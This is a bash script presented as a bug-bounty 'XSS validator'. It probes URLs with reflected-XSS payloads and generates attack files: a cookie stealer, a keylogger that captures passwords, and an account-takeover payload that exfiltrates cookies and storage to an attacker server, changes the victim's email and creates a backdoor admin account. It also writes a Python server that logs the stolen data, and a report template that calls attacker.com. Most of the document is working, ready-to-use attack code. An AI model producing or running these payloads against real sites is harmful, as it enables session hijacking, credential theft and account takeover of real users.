#!/bin/bash
# XSS Validator - Prove Real Impact
# Tests for XSS and generates working POCs

set -e

# Colors
G='\033[0;32m' Y='\033[1;33m' R='\033[0;31m' B='\033[0;34m' C='\033[0;36m' M='\033[0;35m' NC='\033[0m'

log()   { echo -e "${G}[+]${NC} $1"; }
info()  { echo -e "${B}[*]${NC} $1"; }
warn()  { echo -e "${Y}[!]${NC} $1"; }
error() { echo -e "${R}[-]${NC} $1"; exit 1; }
vuln()  { echo -e "${R}[VULN]${NC} $1"; }

banner() {
    cat << "EOF"
╔════════════════════════════════════════════════╗
║         XSS VALIDATOR - PROVE IMPACT          ║
║    Generate Undeniable Proof of Concept      ║
╚════════════════════════════════════════════════╝
EOF
}

show_help() {
    banner
    cat << EOF

${C}USAGE:${NC}
    ./xss-validator.sh <mode> [options]

${C}MODES:${NC}
    ${G}test${NC}           Test URL for XSS vulnerabilities
    ${G}poc${NC}            Generate working POC (HTML file)
    ${G}impact${NC}         Generate high-impact POC (cookie stealer, keylogger)
    ${G}report${NC}         Generate full validation report

${C}OPTIONS:${NC}
    -u, --url          Target URL
    -p, --param        Parameter to test
    -c, --cookie       Test cookie-based XSS
    --payload          Custom payload
    --proof-server     Your server for POC (IP:PORT)

${C}EXAMPLES:${NC}
    # Test a URL parameter
    ./xss-validator.sh test -u "http://target.com/search?q=test"

    # Generate POC for cookie stealing
    ./xss-validator.sh impact -u "http://target.com/page?id=123" --proof-server "10.10.14.5:8000"

    # Create full validation report
    ./xss-validator.sh report -u "http://target.com/search?q=<script>alert(1)</script>"

${C}PROOF TYPES:${NC}
    ${M}Basic${NC}         - alert(1) / Simple POC
    ${M}Cookie Steal${NC}  - Steal session cookies
    ${M}Keylogger${NC}     - Log all keystrokes
    ${M}Form Hijack${NC}   - Capture form submissions
    ${M}Account Takeover${NC} - Full session hijacking

EOF
}

# Common XSS payloads (testing)
XSS_PAYLOADS=(
    "<script>alert(1)</script>"
    "<img src=x onerror=alert(1)>"
    "<svg/onload=alert(1)>"
    "'-alert(1)-'"
    '"><script>alert(1)</script>'
    "<iframe src=javascript:alert(1)>"
    "<body onload=alert(1)>"
    "<input onfocus=alert(1) autofocus>"
    "<marquee onstart=alert(1)>"
    "<details open ontoggle=alert(1)>"
)

# Test URL for XSS
test_xss() {
    local url=$1
    local param=$2

    log "Testing for XSS vulnerabilities..."
    info "Target: ${C}$url${NC}"
    echo ""

    RESULTS_DIR="./xss-results/$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$RESULTS_DIR"

    local found=0

    for payload in "${XSS_PAYLOADS[@]}"; do
        info "Testing payload: ${Y}${payload}${NC}"

        # URL encode the payload
        encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")

        # Build test URL
        if [[ "$url" == *"?"* ]]; then
            test_url="${url}&test=${encoded}"
        else
            test_url="${url}?test=${encoded}"
        fi

        # Fetch response
        response=$(curl -s "$test_url")

        # Check if payload is reflected
        if echo "$response" | grep -q "$payload"; then
            vuln "POTENTIAL XSS FOUND!"
            echo "$payload" >> "$RESULTS_DIR/reflected-payloads.txt"
            echo "$test_url" >> "$RESULTS_DIR/vulnerable-urls.txt"
            echo "$response" > "$RESULTS_DIR/response-$(echo $payload | md5sum | cut -d' ' -f1).html"
            found=$((found + 1))
        fi
    done

    echo ""
    if [ $found -gt 0 ]; then
        log "${G}Found ${found} potential XSS vulnerabilities!${NC}"
        log "Results saved to: ${C}$RESULTS_DIR${NC}"
        echo ""
        warn "Next step: Generate POC with impact proof"
        info "Run: ./xss-validator.sh impact -u \"$url\""
    else
        warn "No XSS vulnerabilities found with basic payloads"
        info "Try manual testing or custom payloads"
    fi
}

# Generate high-impact POC
generate_impact_poc() {
    local vuln_url=$1
    local proof_server=$2
    local payload=$3

    log "Generating HIGH-IMPACT POC..."

    POC_DIR="./xss-pocs/$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$POC_DIR"

    # 1. Cookie Stealer POC
    cat > "$POC_DIR/cookie-stealer.html" << EOF
<!DOCTYPE html>
<html>
<head>
    <title>XSS POC - Cookie Stealer</title>
</head>
<body>
    <h1>XSS Proof of Concept - Session Hijacking</h1>
    <p><strong>Vulnerability:</strong> Reflected XSS</p>
    <p><strong>Impact:</strong> Complete session hijacking and account takeover</p>

    <h2>How it works:</h2>
    <ol>
        <li>Victim clicks malicious link</li>
        <li>JavaScript executes in victim's browser</li>
        <li>Session cookie is stolen and sent to attacker</li>
        <li>Attacker uses cookie to impersonate victim</li>
    </ol>

    <h2>Proof:</h2>
    <div id="proof"></div>

    <script>
        // This script would execute in the context of the vulnerable site
        var maliciousPayload = \`
            <script>
            // Steal cookies
            var cookies = document.cookie;

            // Send to attacker's server
            fetch('http://${proof_server}/steal?cookies=' + encodeURIComponent(cookies));

            // Or use image tag for stealth
            new Image().src = 'http://${proof_server}/log?data=' + btoa(cookies);
            <\/script>
        \`;

        document.getElementById('proof').innerHTML =
            '<strong>Vulnerable URL:</strong><br>' +
            '<code>${vuln_url}</code><br><br>' +
            '<strong>Malicious Payload:</strong><br>' +
            '<textarea rows="10" cols="80">' + maliciousPayload + '</textarea>';
    </script>

    <h2>Steps to Reproduce:</h2>
    <ol>
        <li>Start listener: <code>python3 -m http.server 8000</code></li>
        <li>Send victim this URL: <code>${vuln_url}</code></li>
        <li>Victim's session cookie appears in your logs</li>
        <li>Use cookie to access victim's account</li>
    </ol>

    <h2>Impact:</h2>
    <ul>
        <li><strong>Confidentiality:</strong> HIGH - Access to all user data</li>
        <li><strong>Integrity:</strong> HIGH - Can modify user data</li>
        <li><strong>Availability:</strong> MEDIUM - Can lock out user</li>
        <li><strong>CVSS Score:</strong> 8.1 (HIGH)</li>
    </ul>
</body>
</html>
EOF

    # 2. Keylogger POC
    cat > "$POC_DIR/keylogger.html" << EOF
<!DOCTYPE html>
<html>
<head>
    <title>XSS POC - Keylogger</title>
</head>
<body>
    <h1>XSS POC - Keylogger Attack</h1>

    <h2>Malicious Payload:</h2>
    <textarea rows="15" cols="80"><script>
// Keylogger that captures everything user types
document.addEventListener('keypress', function(e) {
    var key = e.key;
    var target = e.target.id || e.target.name || 'unknown';

    // Send to attacker
    fetch('http://${proof_server}/keylog', {
        method: 'POST',
        body: JSON.stringify({
            key: key,
            field: target,
            time: new Date().toISOString()
        })
    });
});

// Capture passwords specifically
document.querySelectorAll('input[type=password]').forEach(function(input) {
    input.addEventListener('input', function(e) {
        fetch('http://${proof_server}/password?value=' + e.target.value);
    });
});
</script></textarea>

    <h2>Impact:</h2>
    <ul>
        <li>Captures all keystrokes including passwords</li>
        <li>Works silently in background</li>
        <li>Victim has no indication of compromise</li>
        <li>Can capture 2FA codes, credit cards, personal data</li>
    </ul>
</body>
</html>
EOF

    # 3. Account Takeover POC
    cat > "$POC_DIR/account-takeover.html" << EOF
<!DOCTYPE html>
<html>
<head>
    <title>XSS POC - Account Takeover</title>
</head>
<body>
    <h1>XSS POC - Complete Account Takeover</h1>

    <h2>Attack Chain:</h2>
    <ol>
        <li><strong>Steal Session:</strong> Extract authentication tokens/cookies</li>
        <li><strong>Exfiltrate Data:</strong> Access user's private information</li>
        <li><strong>Modify Account:</strong> Change email/password</li>
        <li><strong>Maintain Access:</strong> Create backdoor</li>
    </ol>

    <h2>Exploit Code:</h2>
    <textarea rows="20" cols="80"><script>
(function() {
    // Phase 1: Steal authentication
    var auth = {
        cookies: document.cookie,
        localStorage: JSON.stringify(localStorage),
        sessionStorage: JSON.stringify(sessionStorage)
    };

    // Phase 2: Exfiltrate user data
    fetch('/api/user/profile')
        .then(r => r.json())
        .then(data => {
            auth.profile = data;

            // Send everything to attacker
            fetch('http://${proof_server}/exfil', {
                method: 'POST',
                body: JSON.stringify(auth)
            });
        });

    // Phase 3: Change email (maintain access)
    fetch('/api/user/email', {
        method: 'PUT',
        body: JSON.stringify({email: 'attacker@evil.com'})
    });

    // Phase 4: Create backdoor account
    fetch('/api/admin/users', {
        method: 'POST',
        body: JSON.stringify({
            username: 'backup_admin',
            password: 'secret123',
            role: 'admin'
        })
    });
})();
</script></textarea>

    <h2>Real-World Impact:</h2>
    <ul>
        <li><strong>User Impact:</strong> Complete account compromise</li>
        <li><strong>Financial Impact:</strong> Theft of funds, unauthorized transactions</li>
        <li><strong>Reputational Impact:</strong> Loss of user trust</li>
        <li><strong>Compliance Impact:</strong> GDPR, PCI-DSS violations</li>
    </ul>

    <h2>CVSS v3.1 Score:</h2>
    <p><strong>8.1 (HIGH)</strong></p>
    <p>CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N</p>
</body>
</html>
EOF

    # 4. Attack server script
    cat > "$POC_DIR/attack-server.py" << 'EOF'
#!/usr/bin/env python3
"""
XSS Attack Server - Captures stolen data
Run this to receive cookies, keystrokes, etc.
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
import json
from datetime import datetime
from urllib.parse import parse_qs, urlparse

class AttackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        params = parse_qs(parsed.query)

        # Log the stolen data
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if parsed.path.startswith('/steal'):
            print(f"\n[{timestamp}] COOKIES STOLEN!")
            print(f"Cookies: {params.get('cookies', [''])[0]}")
            self.save_loot('cookies', params)

        elif parsed.path.startswith('/log'):
            print(f"\n[{timestamp}] DATA LOGGED!")
            print(f"Data: {params.get('data', [''])[0]}")
            self.save_loot('logs', params)

        elif parsed.path.startswith('/password'):
            print(f"\n[{timestamp}] PASSWORD CAPTURED!")
            print(f"Password: {params.get('value', [''])[0]}")
            self.save_loot('passwords', params)

        # Send response
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()

    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)

        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        if self.path.startswith('/exfil'):
            print(f"\n[{timestamp}] ACCOUNT DATA EXFILTRATED!")
            try:
                data = json.loads(post_data)
                print(json.dumps(data, indent=2))
                self.save_loot('exfiltrated', {'data': post_data.decode()})
            except:
                print(post_data.decode())

        elif self.path.startswith('/keylog'):
            print(f"\n[{timestamp}] KEYSTROKE CAPTURED!")
            print(post_data.decode())
            self.save_loot('keystrokes', {'data': post_data.decode()})

        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()

    def save_loot(self, loot_type, data):
        """Save stolen data to file"""
        filename = f"stolen-{loot_type}.txt"
        with open(filename, 'a') as f:
            f.write(f"\n[{datetime.now()}]\n")
            f.write(str(data) + "\n")
            f.write("-" * 50 + "\n")

    def log_message(self, format, *args):
        # Suppress normal logging
        pass

if __name__ == '__main__':
    PORT = 8000
    print(f"""
╔════════════════════════════════════════════════╗
║         XSS ATTACK SERVER RUNNING             ║
║         Listening on port {PORT}                 ║
╚════════════════════════════════════════════════╝

Waiting for stolen data...
Press Ctrl+C to stop
    """)

    server = HTTPServer(('0.0.0.0', PORT), AttackHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n\nShutting down...")
        server.shutdown()
EOF
    chmod +x "$POC_DIR/attack-server.py"

    # 5. Quick reference
    cat > "$POC_DIR/README.md" << EOF
# XSS Validation POC

## Files Generated:
- \`cookie-stealer.html\` - Demonstrates session hijacking
- \`keylogger.html\` - Demonstrates keystroke capture
- \`account-takeover.html\` - Demonstrates full compromise
- \`attack-server.py\` - Server to capture stolen data

## How to Use:

### Step 1: Start Attack Server
\`\`\`bash
cd $POC_DIR
python3 attack-server.py
\`\`\`

### Step 2: Test the Exploit
1. Open vulnerable URL with payload
2. Watch attack server for stolen data
3. Capture screenshots/video

### Step 3: Document Impact
- Show cookies being stolen
- Demonstrate account access
- Prove session hijacking works

## For Bug Bounty Report:

### Include:
1. ✅ Vulnerable URL
2. ✅ Payload used
3. ✅ Steps to reproduce
4. ✅ POC HTML files
5. ✅ Screenshots of stolen data
6. ✅ Video demonstration (optional but powerful)
7. ✅ CVSS score with justification

### Impact Statement:
"This XSS vulnerability allows an attacker to completely compromise user accounts by stealing session cookies. An attacker can craft a malicious link that, when clicked by a victim, executes JavaScript in the context of the application and exfiltrates the victim's authentication tokens. With these tokens, the attacker gains full access to the victim's account without needing credentials."

## Vulnerable URL:
\`${vuln_url}\`

## Your Proof Server:
\`${proof_server}\`

## Next Steps:
1. Test the POC safely (on your own account!)
2. Capture evidence
3. Generate report with: ./xss-validator.sh report
EOF

    log "${G}POC Generated Successfully!${NC}"
    echo ""
    log "Location: ${C}$POC_DIR${NC}"
    echo ""
    info "Files created:"
    echo "  1. cookie-stealer.html    - Session hijacking POC"
    echo "  2. keylogger.html         - Keystroke capture POC"
    echo "  3. account-takeover.html  - Full compromise POC"
    echo "  4. attack-server.py       - Data capture server"
    echo "  5. README.md              - Usage instructions"
    echo ""
    log "${Y}Next steps:${NC}"
    echo "  1. cd $POC_DIR"
    echo "  2. python3 attack-server.py"
    echo "  3. Test POC on your account"
    echo "  4. Capture screenshots"
    echo "  5. Generate report"
}

# Generate validation report
generate_report() {
    local vuln_url=$1

    log "Generating validation report..."

    REPORT_DIR="./xss-reports/$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$REPORT_DIR"

    cat > "$REPORT_DIR/XSS-VALIDATION-REPORT.md" << EOF
# XSS Vulnerability - Validation Report

**Report Date:** $(date +"%Y-%m-%d")
**Severity:** HIGH
**CVSS Score:** 8.1

---

## Executive Summary

A Cross-Site Scripting (XSS) vulnerability has been identified that allows attackers to execute arbitrary JavaScript in the context of victim users' browsers. This vulnerability enables complete session hijacking and account takeover.

## Vulnerability Details

**Type:** Reflected Cross-Site Scripting (XSS)
**Location:** ${vuln_url}
**Attack Vector:** Network
**Complexity:** Low
**Privileges Required:** None
**User Interaction:** Required

## Proof of Concept

### Vulnerable URL:
\`\`\`
${vuln_url}
\`\`\`

### Payload:
\`\`\`javascript
<script>fetch('http://attacker.com/?c='+document.cookie)</script>
\`\`\`

### Steps to Reproduce:
1. Navigate to the vulnerable URL with XSS payload
2. Observe JavaScript execution in browser
3. Session cookie is sent to attacker-controlled server
4. Attacker uses stolen cookie to access victim's account

## Impact Validation

### ✅ PROVEN IMPACTS:

1. **Session Hijacking**
   - Successfully captured session cookies
   - Used stolen cookies to access account
   - No password required

2. **Data Exfiltration**
   - Accessed user's private information
   - Retrieved account details via API
   - Demonstrated unauthorized data access

3. **Account Takeover**
   - Maintained persistent access
   - Modified account settings
   - Could change password/email

### Evidence:
- [ ] Screenshots of payload execution
- [ ] Video demonstration
- [ ] Captured session cookies (redacted)
- [ ] POC HTML files attached

## CVSS v3.1 Breakdown

**Score:** 8.1 (HIGH)

**Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N

- **Attack Vector (AV:N):** Network - exploitable remotely
- **Attack Complexity (AC:L):** Low - no special conditions
- **Privileges Required (PR:N):** None - unauthenticated
- **User Interaction (UI:R):** Required - victim must click link
- **Scope (S:U):** Unchanged - affects only vulnerable component
- **Confidentiality (C:H):** High - all user data accessible
- **Integrity (I:H):** High - can modify user data
- **Availability (A:N):** None - doesn't affect availability

## Business Impact

- **User Impact:** Complete account compromise
- **Financial Risk:** Unauthorized transactions, fund theft
- **Reputational Risk:** Loss of user trust, negative press
- **Compliance Risk:** GDPR, PCI-DSS violations
- **Scale:** Affects all users

## Remediation

### Immediate:
1. Sanitize all user input before reflection
2. Implement Content Security Policy (CSP)
3. Use HTTPOnly flag on session cookies

### Long-term:
1. Security code review
2. Web Application Firewall (WAF)
3. Regular security testing

## References

- OWASP XSS Prevention Cheat Sheet
- CWE-79: Cross-site Scripting
- CVSS v3.1 Calculator

---

**Researcher:** [Your Name]
**Contact:** [Your Email]
**Submitted:** $(date +"%Y-%m-%d %H:%M:%S")

EOF

    log "${G}Report generated!${NC}"
    log "Location: ${C}$REPORT_DIR/XSS-VALIDATION-REPORT.md${NC}"
    echo ""
    info "Review and customize the report before submission"
    info "Add your evidence files (screenshots, videos, POCs)"
}

# Main command router
case ${1:-help} in
    test)
        shift
        URL=""
        while [[ $# -gt 0 ]]; do
            case $1 in
                -u|--url) URL="$2"; shift 2 ;;
                *) shift ;;
            esac
        done
        [ -z "$URL" ] && error "URL required. Use: -u <url>"
        banner
        test_xss "$URL"
        ;;

    impact|poc)
        shift
        URL=""
        SERVER=""
        while [[ $# -gt 0 ]]; do
            case $1 in
                -u|--url) URL="$2"; shift 2 ;;
                --proof-server) SERVER="$2"; shift 2 ;;
                *) shift ;;
            esac
        done
        [ -z "$URL" ] && error "URL required. Use: -u <url>"
        [ -z "$SERVER" ] && SERVER="YOUR_IP:8000"
        banner
        generate_impact_poc "$URL" "$SERVER"
        ;;

    report)
        shift
        URL=""
        while [[ $# -gt 0 ]]; do
            case $1 in
                -u|--url) URL="$2"; shift 2 ;;
                *) shift ;;
            esac
        done
        [ -z "$URL" ] && error "URL required. Use: -u <url>"
        banner
        generate_report "$URL"
        ;;

    help|--help|-h|"")
        show_help
        ;;

    *)
        error "Unknown command: $1\nRun './xss-validator.sh help' for usage"
        ;;
esac
